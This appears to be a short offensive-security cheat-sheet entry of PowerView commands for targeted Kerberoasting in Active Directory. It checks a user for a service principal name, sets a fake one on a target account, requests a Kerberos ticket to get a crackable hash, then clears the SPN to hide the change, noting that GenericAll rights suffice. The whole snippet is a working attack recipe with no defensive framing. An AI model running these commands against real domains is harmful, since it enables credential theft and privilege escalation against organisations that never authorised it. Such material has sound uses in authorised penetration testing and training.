```
# Make sur that the target account has no SPN
Get-DomainUser 'ethan' | Select serviceprincipalname

# Set the SPN
Set-DomainObject -Identity '<USER>' -Set @{serviceprincipalname='<SPN>'}

# Obtain a kerberoast hash
$User = Get-DomainUser '<USER>'
$User | Get-DomainSPNTicket | fl

# Clear the SPNs of the target account
$User | Select serviceprincipalname
Set-DomainObject -Identity victimuser -Clear serviceprincipalname
```

-> Should work with generic all permission